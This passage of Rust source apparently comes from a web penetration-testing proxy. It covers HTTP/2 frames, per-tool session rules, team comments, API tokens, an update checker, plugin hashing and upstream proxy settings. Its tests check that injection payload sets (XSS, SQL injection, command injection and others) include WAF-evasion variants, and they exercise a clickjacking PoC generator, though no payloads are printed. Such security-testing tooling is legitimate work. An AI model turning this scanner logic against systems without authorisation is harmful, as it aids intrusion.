        "SETTINGS" => 0x4,
        "PUSH_PROMISE" => 0x5,
        "PING" => 0x6,
        "GOAWAY" => 0x7,
        "WINDOW_UPDATE" => 0x8,
        "CONTINUATION" => 0x9,
        other => return Err(anyhow!("unknown HTTP/2 frame type {other}")),
    };
    let len = payload.len();
    if len > 0xffffff {
        return Err(anyhow!("frame payload too large"));
    }
    let mut out = vec![(len >> 16) as u8, (len >> 8) as u8, len as u8, t, flags];
    out.extend_from_slice(&(stream_id & 0x7fffffff).to_be_bytes());
    out.extend_from_slice(payload);
    Ok(out)
}

// ------------------------------------------------------------ session rule chains

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct SessionRule {
    pub name: String,
    /// Tools this rule applies to: proxy, repeater, intruder, scanner,
    /// crawler, hunt, or * for all.
    pub tools: Vec<String>,
    /// set-header | remove-header | set-cookie | extract-token
    pub action: String,
    pub header: String,
    pub value: String,
    pub order: i64,
}

/// Apply an ordered session rule chain for one tool to raw headers.
/// Returns the new header list. Extract-token rules are recorded but
/// do not change headers here (token values come from responses).
pub fn apply_session_rules(
    headers: &[(String, String)],
    rules: &[SessionRule],
    tool: &str,
) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = headers.to_vec();
    let mut ordered: Vec<&SessionRule> = rules
        .iter()
        .filter(|r| r.tools.iter().any(|t| t == "*" || t == tool))
        .collect();
    ordered.sort_by_key(|r| r.order);
    for rule in ordered {
        match rule.action.as_str() {
            "set-header" => {
                out.retain(|(k, _)| !k.eq_ignore_ascii_case(&rule.header));
                out.push((rule.header.clone(), rule.value.clone()));
            }
            "remove-header" => {
                out.retain(|(k, _)| !k.eq_ignore_ascii_case(&rule.header));
            }
            "set-cookie" => {
                // Merge one cookie into the Cookie header.
                let existing = out
                    .iter()
                    .find(|(k, _)| k.eq_ignore_ascii_case("cookie"))
                    .map(|(_, v)| v.clone())
                    .unwrap_or_default();
                let name = rule.value.split('=').next().unwrap_or("").trim();
                let mut parts: Vec<String> = existing
                    .split(';')
                    .map(|p| p.trim().to_string())
                    .filter(|p| !p.is_empty() && !p.starts_with(&format!("{name}=")))
                    .collect();
                parts.push(rule.value.clone());
                out.retain(|(k, _)| !k.eq_ignore_ascii_case("cookie"));
                out.push(("Cookie".to_string(), parts.join("; ")));
            }
            _ => {}
        }
    }
    out
}

impl Store {
    pub fn session_rule_add(&self, rule: &SessionRule) -> Result<i64> {
        self.conn().execute(
            "INSERT INTO session_rules (name,tools,action,header,value,ord) VALUES (?1,?2,?3,?4,?5,?6)",
            params![
                rule.name,
                serde_json::to_string(&rule.tools)?,
                rule.action,
                rule.header,
                rule.value,
                rule.order
            ],
        )?;
        Ok(self.conn().last_insert_rowid())
    }
    pub fn session_rules(&self) -> Result<Vec<SessionRule>> {
        let mut stmt = self.conn().prepare(
            "SELECT name,tools,action,header,value,ord FROM session_rules ORDER BY ord, id",
        )?;
        let rows = stmt.query_map([], |row| {
            let tools_json: String = row.get(1)?;
            Ok(SessionRule {
                name: row.get(0)?,
                tools: serde_json::from_str(&tools_json).unwrap_or_default(),
                action: row.get(2)?,
                header: row.get(3)?,
                value: row.get(4)?,
                order: row.get(5)?,
            })
        })?;
        let mut out = Vec::new();
        for r in rows {
            out.push(r?);
        }
        Ok(out)
    }
    pub fn session_rule_remove(&self, name: &str) -> Result<()> {
        self.conn()
            .execute("DELETE FROM session_rules WHERE name = ?1", params![name])?;
        Ok(())
    }
}

// ------------------------------------------------------------ team collab

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct IssueComment {
    pub id: i64,
    pub finding_id: i64,
    pub author: String,
    pub body: String,
    pub assignee: String,
    pub ts: i64,
}

impl Store {
    pub fn comment_add(
        &self,
        finding_id: i64,
        author: &str,
        body: &str,
        assignee: &str,
    ) -> Result<i64> {
        if self.finding_one(finding_id)?.is_none() {
            return Err(anyhow!("finding {finding_id} not found"));
        }
        self.conn().execute(
            "INSERT INTO issue_comments (finding_id,author,body,assignee,ts) VALUES (?1,?2,?3,?4,?5)",
            params![finding_id, author, body, assignee, now_secs()],
        )?;
        Ok(self.conn().last_insert_rowid())
    }
    pub fn comments(&self, finding_id: Option<i64>) -> Result<Vec<IssueComment>> {
        let mut stmt = self.conn().prepare(
            "SELECT id,finding_id,author,body,assignee,ts FROM issue_comments
             WHERE (?1 IS NULL OR finding_id = ?1) ORDER BY id",
        )?;
        let rows = stmt.query_map(params![finding_id], |row| {
            Ok(IssueComment {
                id: row.get(0)?,
                finding_id: row.get(1)?,
                author: row.get(2)?,
                body: row.get(3)?,
                assignee: row.get(4)?,
                ts: row.get(5)?,
            })
        })?;
        let mut out = Vec::new();
        for r in rows {
            out.push(r?);
        }
        Ok(out)
    }
    /// Create an API token for shared hunt queue access. Only the
    /// SHA-256 hash is stored; the token is shown once.
    pub fn api_token_create(&self, name: &str) -> Result<String> {
        let seed = format!("{}-{}-{}", name, now_secs(), std::process::id());
        let token = format!("fumbo_{}", &sha256_hex(seed.as_bytes())[..40]);
        self.conn().execute(
            "INSERT INTO api_tokens (token_hash,name,created) VALUES (?1,?2,?3)",
            params![sha256_hex(token.as_bytes()), name, now_secs()],
        )?;
        Ok(token)
    }
    pub fn api_token_valid(&self, token: &str) -> bool {
        if token.is_empty() {
            return false;
        }
        self.conn()
            .query_row(
                "SELECT COUNT(*) FROM api_tokens WHERE token_hash = ?1",
                params![sha256_hex(token.as_bytes())],
                |r| r.get::<_, i64>(0),
            )
            .map(|n| n > 0)
            .unwrap_or(false)
    }
    pub fn api_token_revoke(&self, name: &str) -> Result<()> {
        self.conn()
            .execute("DELETE FROM api_tokens WHERE name = ?1", params![name])?;
        Ok(())
    }
}

// ------------------------------------------------------------ update check

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct UpdateInfo {
    pub current: String,
    pub latest: String,
    pub update_available: bool,
    pub download_url: String,
    pub notes: String,
    #[serde(default)]
    pub installer_name: String,
    #[serde(default)]
    pub installer_url: String,
    #[serde(default)]
    pub installer_sha256: String,
    #[serde(default)]
    pub checksums_url: String,
}

/// Pick the installer asset for this OS from a GitHub release assets list.
/// Windows prefers fumbo-*-setup.exe, Linux a .deb/AppImage/tarball,
/// macOS a .dmg/zip. Returns (name, url, sha256-from-digest).
pub fn pick_installer_asset(value: &serde_json::Value) -> (String, String, String, String) {
    let assets = value["assets"].as_array().cloned().unwrap_or_default();
    let mut checksums_url = String::new();
    let mut best: Option<(i32, String, String, String)> = None;
    for a in &assets {
        let name = a["name"].as_str().unwrap_or("").to_string();
        let url = a["browser_download_url"].as_str().unwrap_or("").to_string();
        if name.eq_ignore_ascii_case("SHA256SUMS") || name.eq_ignore_ascii_case("SHA256SUMS.txt") {
            checksums_url = url.clone();
            continue;
        }
        let lower = name.to_lowercase();
        let score = if cfg!(windows) {
            if lower.ends_with("-setup.exe") {
                100
            } else if lower.ends_with(".exe") {
                60
            } else if lower.contains("windows") && lower.ends_with(".zip") {
                40
            } else {
                0
            }
        } else if cfg!(target_os = "macos") {
            if lower.ends_with(".dmg") {
                100
            } else if lower.contains("macos") || lower.contains("darwin") {
                60
            } else {
                0
            }
        } else if lower.ends_with(".deb") {
            100
        } else if lower.ends_with(".appimage") {
            90
        } else if lower.contains("linux") && (lower.ends_with(".tar.gz") || lower.ends_with(".zip"))
        {
            60
        } else {
            0
        };
        if score > 0 && best.as_ref().map(|b| score > b.0).unwrap_or(true) {
            let digest = a["digest"]
                .as_str()
                .unwrap_or("")
                .trim_start_matches("sha256:")
                .to_string();
            best = Some((score, name, url, digest));
        }
    }
    match best {
        Some((_, n, u, d)) => (n, u, d, checksums_url),
        None => (String::new(), String::new(), String::new(), checksums_url),
    }
}

/// Extract the expected sha256 for `name` from SHA256SUMS text.
pub fn checksum_for(sums_text: &str, name: &str) -> Option<String> {
    for line in sums_text.lines() {
        let mut parts = line.split_whitespace();
        let hash = parts.next()?;
        let file = parts.next()?.trim_start_matches('*');
        if file == name || file.ends_with(&format!("/{name}")) {
            return Some(hash.to_lowercase());
        }
    }
    None
}

pub fn version_newer(latest: &str, current: &str) -> bool {
    let parse = |v: &str| -> Vec<u64> {
        v.trim_start_matches('v')
            .split(['.', '-'])
            .map(|p| p.parse().unwrap_or(0))
            .collect()
    };
    let (a, b) = (parse(latest), parse(current));
    for i in 0..a.len().max(b.len()) {
        let (x, y) = (
            a.get(i).copied().unwrap_or(0),
            b.get(i).copied().unwrap_or(0),
        );
        if x != y {
            return x > y;
        }
    }
    false
}

/// Parse a GitHub releases/latest JSON body. Opt-in only: Fumbo never
/// checks silently, and never installs without the user.
pub fn parse_github_release(json_text: &str, current: &str) -> Result<UpdateInfo> {
    let value: serde_json::Value = serde_json::from_str(json_text)?;
    let latest = value["tag_name"]
        .as_str()
        .ok_or_else(|| anyhow!("release JSON has no tag_name"))?
        .to_string();
    let (installer_name, installer_url, installer_sha256, checksums_url) =
        pick_installer_asset(&value);
    Ok(UpdateInfo {
        update_available: version_newer(&latest, current),
        current: current.to_string(),
        latest,
        download_url: value["html_url"].as_str().unwrap_or("").to_string(),
        notes: value["body"]
            .as_str()
            .filter(|b| !b.trim().is_empty())
            .or_else(|| value["name"].as_str())
            .unwrap_or("")
            .to_string(),
        installer_name,
        installer_url,
        installer_sha256,
        checksums_url,
    })
}

pub fn verify_checksum(data: &[u8], expected_sha256: &str) -> bool {
    sha256_hex(data).eq_ignore_ascii_case(expected_sha256.trim())
}

// ------------------------------------------------------------ plugin registry

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct RegistryEntry {
    pub name: String,
    pub version: String,
    pub description: String,
    /// Local path or git URL (https://...git) the plugin installs from.
    pub source: String,
    pub hooks: Vec<String>,
    /// SHA-256 of the plugin bundle (see bundle_hash). Empty = unverified.
    #[serde(default)]
    pub sha256: String,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Registry {
    pub plugins: Vec<RegistryEntry>,
}

pub fn parse_registry(text: &str) -> Result<Registry> {
    Ok(serde_json::from_str(text)?)
}

/// Deterministic bundle hash: sorted relative paths + file bytes.
/// Signing is checksum pinning in the registry you trust; there is no
/// central store and no fake hosted service.
pub fn bundle_hash(files: &[(String, Vec<u8>)]) -> String {
    let mut sorted: Vec<&(String, Vec<u8>)> = files.iter().collect();
    sorted.sort_by(|a, b| a.0.cmp(&b.0));
    let mut hasher = Sha256::new();
    for (path, bytes) in sorted {
        hasher.update(path.as_bytes());
        hasher.update([0u8]);
        hasher.update(bytes);
        hasher.update([0u8]);
    }
    format!("{:x}", hasher.finalize())
}

// ------------------------------------------------------------ TLS / upstream settings

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct TlsSettings {
    /// tls12 | tls13 | both
    pub versions: String,
    pub alpn: Vec<String>,
    pub client_cert_pem: String,
    pub client_key_pem: String,
    /// Upstream proxy: http://host:port or socks5://host:port
    pub upstream_proxy: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum UpstreamProxy {
    None,
    Http { host: String, port: u16 },
    Socks5 { host: String, port: u16 },
}

pub fn parse_upstream_proxy(text: &str) -> Result<UpstreamProxy> {
    let text = text.trim();
    if text.is_empty() {
        return Ok(UpstreamProxy::None);
    }
    let (scheme, rest) = text.split_once("://").ok_or_else(|| {
        anyhow!("upstream proxy needs scheme: http://host:port or socks5://host:port")
    })?;
    let (host, port) = rest
        .rsplit_once(':')
        .ok_or_else(|| anyhow!("upstream proxy needs host:port"))?;
    let port: u16 = port
        .parse()
        .map_err(|_| anyhow!("bad upstream proxy port"))?;
    match scheme {
        "http" => Ok(UpstreamProxy::Http {
            host: host.to_string(),
            port,
        }),
        "socks5" | "socks" => Ok(UpstreamProxy::Socks5 {
            host: host.to_string(),
            port,
        }),
        other => Err(anyhow!("unsupported upstream proxy scheme {other}")),
    }
}

impl Store {
    pub fn tls_settings_save(&self, settings: &TlsSettings) -> Result<()> {
        parse_upstream_proxy(&settings.upstream_proxy)?;
        self.conn().execute(
            "INSERT INTO settings (key,value) VALUES ('tls', ?1)
             ON CONFLICT(key) DO UPDATE SET value = ?1",
            params![serde_json::to_string(settings)?],
        )?;
        Ok(())
    }
    pub fn tls_settings(&self) -> Result<TlsSettings> {
        let value: Option<String> = self
            .conn()
            .query_row("SELECT value FROM settings WHERE key = 'tls'", [], |r| {
                r.get(0)
            })
            .ok();
        Ok(match value {
            Some(text) => serde_json::from_str(&text).unwrap_or_default(),
            None => TlsSettings {
                versions: "both".into(),
                alpn: vec!["h2".into(), "http/1.1".into()],
                ..Default::default()
            },
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn payload_variants_cover_contexts() {
        for check in ["xss", "sqli", "ssti", "cmdi", "traversal", "redirect"] {
            let variants = payload_variants(check);
            assert!(variants.len() >= 4, "{check} variants: {}", variants.len());
            assert!(
                variants.iter().any(|v| v.context.contains("waf")),
                "{check} needs a WAF variant"
            );
        }
        assert_eq!(fill_variant("a{token}b{original}", "T", "1"), "aTb1");
    }

    #[test]
    fn cron_next_and_match() {
        // 2026-12-18 21:00 UTC is a Friday. Daily 03:17 next is next day.
        let ts = 1797627600; // fixed reference, parts checked below
        let (minute, hour, _dom, _month, _dow) = ts_parts(ts);
        assert_eq!((hour, minute), (21, 0), "ts_parts for {ts}");
        let next = cron_next("17 3 * * *", ts).unwrap();
        let (m, h, ..) = ts_parts(next);
        assert_eq!((h, m), (3, 17));
        assert!(next > ts && next - ts < 86400);
        assert!(cron_matches("*/15 * * * *", 30, 5, 1, 1, 1).unwrap());
        assert!(!cron_matches("*/15 * * * *", 31, 5, 1, 1, 1).unwrap());
        assert!(cron_matches("0 9 * * 1-5", 0, 9, 1, 1, 3).unwrap());
        assert!(cron_next("bad cron", ts).is_err());
    }

    #[test]
    fn profiles_schedule_ci() {
        let store = Store::open_memory().unwrap();
        assert!(store.profiles().unwrap().iter().any(|p| p.name == "deep"));
        let id = store
            .schedule_add("nightly", "17 3 * * *", "standard", "https://target/")
            .unwrap();
        assert_eq!(store.schedules().unwrap().len(), 1);
        assert!(store
            .schedule_due(now_secs() + 90000)
            .unwrap()
            .iter()
            .any(|s| s.id == id));
        store.schedule_mark_run(id).unwrap();
        let yaml = ci_yaml("github", &store.profile("quick").unwrap()).unwrap();
        assert!(yaml.contains("FUMBO_TARGET") && yaml.contains("--budget 100"));
        assert!(ci_yaml("gitlab", &store.profile("api").unwrap())
            .unwrap()
            .contains("fumbo-scan"));
        assert!(ci_yaml("other", &store.profile("quick").unwrap()).is_err());
    }

    #[test]
    fn h2_frames_roundtrip() {
        let frame = build_h2_frame("PING", 0, 0, b"12345678").unwrap();
        let frames = parse_h2_frames(&frame);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0].frame_type, "PING");
        assert_eq!(frames[0].payload_text, "12345678");
        let mut with_preface = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n".to_vec();
        with_preface.extend(build_h2_frame("SETTINGS", 0, 0, &[0, 3, 0, 0, 0, 100]).unwrap());
        with_preface.extend(build_h2_frame("DATA", 1, 3, b"hello").unwrap());
        let frames = parse_h2_frames(&with_preface);
        assert_eq!(frames.len(), 2);
        assert_eq!(frames[1].stream_id, 3);
        assert!(build_h2_frame("NOPE", 0, 0, b"").is_err());
    }

    #[test]
    fn session_rules_chain_per_tool() {
        let rules = vec![
            SessionRule {
                name: "auth".into(),
                tools: vec!["scanner".into()],
                action: "set-header".into(),
                header: "Authorization".into(),
                value: "Bearer T".into(),
                order: 2,
            },
            SessionRule {
                name: "drop".into(),
                tools: vec!["*".into()],
                action: "remove-header".into(),
                header: "X-Debug".into(),
                value: String::new(),
                order: 1,
            },
            SessionRule {
                name: "cookie".into(),
                tools: vec!["*".into()],
                action: "set-cookie".into(),
                header: String::new(),
                value: "session=abc".into(),
                order: 3,
            },
        ];
        let headers = vec![
            ("X-Debug".to_string(), "1".to_string()),
            ("Cookie".to_string(), "session=old; theme=dark".to_string()),
        ];
        let out = apply_session_rules(&headers, &rules, "scanner");
        assert!(!out.iter().any(|(k, _)| k == "X-Debug"));
        assert!(out
            .iter()
            .any(|(k, v)| k == "Authorization" && v == "Bearer T"));
        assert!(out
            .iter()
            .any(|(k, v)| k == "Cookie" && v.contains("session=abc") && v.contains("theme=dark")));
        let out2 = apply_session_rules(&headers, &rules, "repeater");
        assert!(
            !out2.iter().any(|(k, _)| k == "Authorization"),
            "scanner rule must not leak to repeater"
        );
    }

    #[test]
    fn collab_comments_and_tokens() {
        let store = Store::open_memory().unwrap();
        let (fid, _) = store
            .upsert_finding(&crate::findings::NewFinding {
                check_id: "reflected-xss".into(),
                title: "XSS".into(),
                severity: "high".into(),
                confidence: "firm".into(),
                host: "lab.local".into(),
                path: "/s".into(),
                param: "q".into(),
                evidence: "x".into(),
                cwe: "CWE-79".into(),
                remediation: "encode".into(),
                history_id: 0,
                source: "active".into(),
            })
            .unwrap();
        store
            .comment_add(fid, "sam", "confirmed manually", "ken")
            .unwrap();
        let comments = store.comments(Some(fid)).unwrap();
        assert_eq!(comments.len(), 1);
        assert_eq!(comments[0].assignee, "ken");
        let token = store.api_token_create("team").unwrap();
        assert!(store.api_token_valid(&token));
        assert!(!store.api_token_valid("fumbo_wrong"));
        store.api_token_revoke("team").unwrap();
        assert!(!store.api_token_valid(&token));
    }

    #[test]
    fn update_and_registry_and_upstream() {
        assert!(version_newer("v0.6.0", "0.5.0"));
        assert!(!version_newer("v0.5.0", "0.5.0"));
        let info = parse_github_release(
            "{\"tag_name\":\"v0.6.0\",\"html_url\":\"https://example.invalid/r\",\"name\":\"Six\"}",
            "0.5.0",
        )
        .unwrap();
        assert!(info.update_available);
        assert!(verify_checksum(b"abc", &sha256_hex(b"abc")));
        assert!(!verify_checksum(b"abc", &sha256_hex(b"abd")));
        let hash = bundle_hash(&[
            ("b.txt".into(), b"2".to_vec()),
            ("a.txt".into(), b"1".to_vec()),
        ]);
        let hash2 = bundle_hash(&[
            ("a.txt".into(), b"1".to_vec()),
            ("b.txt".into(), b"2".to_vec()),
        ]);
        assert_eq!(hash, hash2, "bundle hash must be order independent");
        assert_eq!(
            parse_upstream_proxy("socks5://127.0.0.1:1080").unwrap(),
            UpstreamProxy::Socks5 {
                host: "127.0.0.1".into(),
                port: 1080
            }
        );
        assert!(parse_upstream_proxy("ftp://x:1").is_err());
    }

    #[test]
    fn academy_and_clickjack_and_analysis() {
        assert!(academy_lessons().len() >= 7);
        let poc = clickjack_recorder_poc("https://target.example/account");
        assert!(poc.contains("iframe") && poc.contains("Export PoC") && poc.contains("clicks"));
        let analysis = target_analysis(&[], &[], &[]);
        assert_eq!(analysis.endpoint_count, 0);
        assert!(target_analysis_markdown(&analysis).contains("Target analysis"));
    }
}
